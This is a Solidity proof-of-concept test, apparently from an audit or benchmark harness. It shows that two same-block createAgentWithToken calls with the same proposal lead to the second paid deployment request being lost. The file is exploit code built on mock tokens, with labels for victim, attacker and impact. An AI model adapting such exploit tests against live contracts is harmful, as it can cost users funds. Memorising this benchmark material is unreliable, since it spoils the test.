// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L02_r2 is ExhibitHarness {
    address internal user = address(0xBEEF);
    address internal worker = address(0xCAFE);
    bytes32 internal pid1 = bytes32(uint256(0x1234));
    bytes32 internal pid2 = bytes32(uint256(0x5678));
    string internal proposal = "eyJ0eXBlIjoiREEifQ==";
    string internal url1 = "https://server1.example";
    string internal url2 = "https://server2.example";

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        _setup();

        _victim(user);
        _attacker(user);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Same-block duplicate createAgentWithToken with same proposal, different serverURLs.
        // Same projectId is impossible (setProjectId newProject check), so use two fresh projectIds.
        vm.startPrank(user);
        bytes32 req1 = blueprint.createAgentWithToken(pid1, proposal, address(0), url1, address(mockToken));
        bytes32 req2 = blueprint.createAgentWithToken(pid2, proposal, address(0), url2, address(mockToken));
        vm.stopPrank();

        // Worker picks up and finalizes both requests.
        vm.startPrank(worker);
        blueprint.submitDeploymentRequest(pid1, req1);
        blueprint.submitDeploymentRequest(pid2, req2);
        blueprint.submitProofOfDeployment(pid1, req1, "proof1");
        bool ok2;
        try blueprint.submitProofOfDeployment(pid2, req2, "proof2") {
            ok2 = true;
        } catch {
            ok2 = false;
        }
        vm.stopPrank();

        // Harmful outcome claimed: second request lost despite fee paid.
        assertFalse(ok2, "second request was not lost");
    }
}
